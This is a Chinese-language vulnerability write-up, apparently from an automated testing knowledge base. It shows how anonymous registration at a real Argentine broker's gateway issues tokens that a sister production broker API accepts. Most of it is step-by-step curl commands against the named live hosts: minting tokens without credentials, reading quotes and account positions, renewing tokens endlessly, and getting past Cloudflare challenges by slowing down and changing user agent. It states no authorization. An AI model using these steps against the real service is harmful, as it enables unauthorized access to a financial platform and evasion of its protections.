# 匿名注册令牌被跨品牌券商 API 验签接受（真实行情/持仓读取）

## 结论
`POST https://gateway-api.invertironline.com/business-account/register?api-version=1` 无需任何凭据即可签发
RS256 OAuth2 令牌（`iss/aud=IOLOauthServer`，`sub` 递增，`exp=iat+900`）。该令牌不仅在同网关可用，
还被**另一品牌/域名的生产券商 API** `https://api.iolinversiones.com` 的 JWT 验签链路接受：
可读真实行情报价与成交量、账户持仓（AR/US）。即"匿名身份铸造" + "跨品牌信任域共享签名/受众配置"的叠加，
攻击面比单网关自用更大（下游 API 通常被当成"内部信任"）。

> 与本条配套的上游条目：kb `iol-gateway-business-account-register-unauth-oauth2-token-is`（注册接口本身未鉴权、直接签发令牌）。
> 本条只讲**令牌在跨域生产券商 API 上被接受**这一段，避免重复劳动。

## 前置条件
- 两个域均公网可达：`gateway-api.invertironline.com`（发令牌）、`api.iolinversiones.com`（消费令牌）。
- 任意邮箱即可（实测无邮箱验证、无人机校验）；建议用一次性邮箱域并登记 sub 号。
- 请求间隔 ≥3.5s；`curl --noproxy '*'`（代理页会造出假 200，本类第一误报源）。
- 全程只读。

## 复现步骤

### 1) 匿名注册取令牌
```bash
TOK=$(curl -sk --noproxy '*' -X POST \
  'https://gateway-api.invertironline.com/business-account/register?api-version=1' \
  -H 'Content-Type: application/json' \
  -d '{"email":"qa-<ts>@example-openmail.cc","password":"<REDACTED>","origen":1,"version":1}' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["access_token"])')
```
JWT payload 关键字段：
```json
{"sub":"<递增数字>","tiene_producto_api":true,"iss":"IOLOauthServer","aud":"IOLOauthServer","iat":1794630000,"exp":1794630900}
```
判据：HTTP 200 且同时返回 `access_token` / `refresh_token`，`sub` 为顺序号（可批量铸造）。

### 2) 阴性对照：行情端点确实需要鉴权
```http
GET /broker/market-data/GGAL/quote?market=BCBA&term=T0 HTTP/1.1
Host: api.iolinversiones.com
```
实测：`401 / 261B {"error":{"message":"Authorization header is required","code":"UNAUTHORIZED"}}`

### 3) 同一请求带令牌 → 真实行情
```bash
curl -sk --noproxy '*' -H "Authorization: Bearer $TOK" \
  'https://api.iolinversiones.com/broker/market-data/GGAL/quote?market=BCBA&term=T0'
```
实测 `200 / 555B`：`prices{current,open,high,low,previous_close}`、`volume{shares,amount}`。

### 4) 门一：换 symbol，数值必须完全不同
```bash
curl -sk --noproxy '*' -H "Authorization: Bearer $TOK" \
  'https://api.iolinversiones.com/broker/market-data/AL30/quote?market=BCBA&term=T0'
# 实测 200 / 562B，prices 与 volume 与 GGAL 完全不同
```
两个 symbol 数值不同 ⇒ 是真实行情查询，不是静态回显夹具。

### 5) 令牌进入账户持仓面（country 参数路由到不同账户对象）
```bash
curl ... https://api.iolinversiones.com/broker/accounts/AR/positions -H "Authorization: Bearer $TOK"
# 200 / 283B {"account":"AR","currency":"ARS","total_market_value":0,"positions":[]}
curl ... https://api.iolinversiones.com/broker/accounts/US/positions -H "Authorization: Bearer $TOK"
# 200 / 283B {"account":"US","currency":"USD","total_market_value":0,"positions":[]}
```

### 6) 有效期窗口
用签发后已过 13 分钟的 token 重放步骤 3 → 仍 `200`；约 15 分钟后转 `401`。
⇒ 每次都从注册接口现取即可无限续期。

### 7) 如实记录偏差：空户余额接口 500
```bash
GET /broker/accounts/AR/balances  (Bearer)
# 500 / 271B {"error":{"message":"Ocurrió un error al procesar la solicitud","code":"INTERNAL_ERROR"}}
```
`/US/balances` 同样 500。这是**业务/空户异常，不是 401/403 权限拒绝**，不要写成"余额不可访问"或"权限不足"。

### 8) 同令牌在签发方回读自身资料（可选交叉验证）
```bash
GET https://gateway-api.invertironline.com/Customer/personal-data?api-version=1  (Bearer)
# 200 / 230B {"response":{"email":"qa***@example-openmail.cc","phone_verified":false},"status":200}
```

## 判据（同时成立）
1. 匿名注册 200 且直接下发 `access_token`；
2. 无令牌打行情 401，带令牌同一 URL 200 且含真实数值；
3. 换 symbol 数值不同（排除夹具）；
4. `/broker/accounts/<country>/positions` 按 country 返回不同账户/币种；
5. token 在约 15 分钟内可重放。

## 失败/误报排查
- `401 Authorization header is required`：头没发出（被代理剥掉）或 token 过期。
- `401 invalid_token` / `invalid audience`：目标已收紧跨域信任（改 issuer/audience）→ 本条链失效，记 negative。
- `500 INTERNAL_ERROR`：空户业务异常，**不要**登记为权限拒绝。
- `403` + Cloudflare 挑战页：边缘规则，降频换 UA。
- 假 200：本机代理页，必须 `--noproxy '*'` 复核。

## 影响与边界
任何人可匿名获得被生产券商行情/持仓 API 接受的令牌，且可重复注册无限续期；属"身份铸造 + 跨信任域权限扩散"。
本次未取到真实客户资金/余额（空户 500），未做任何写操作（写面另见 kb `iol-broker-anon-token-watchlists-write-and-orders`）。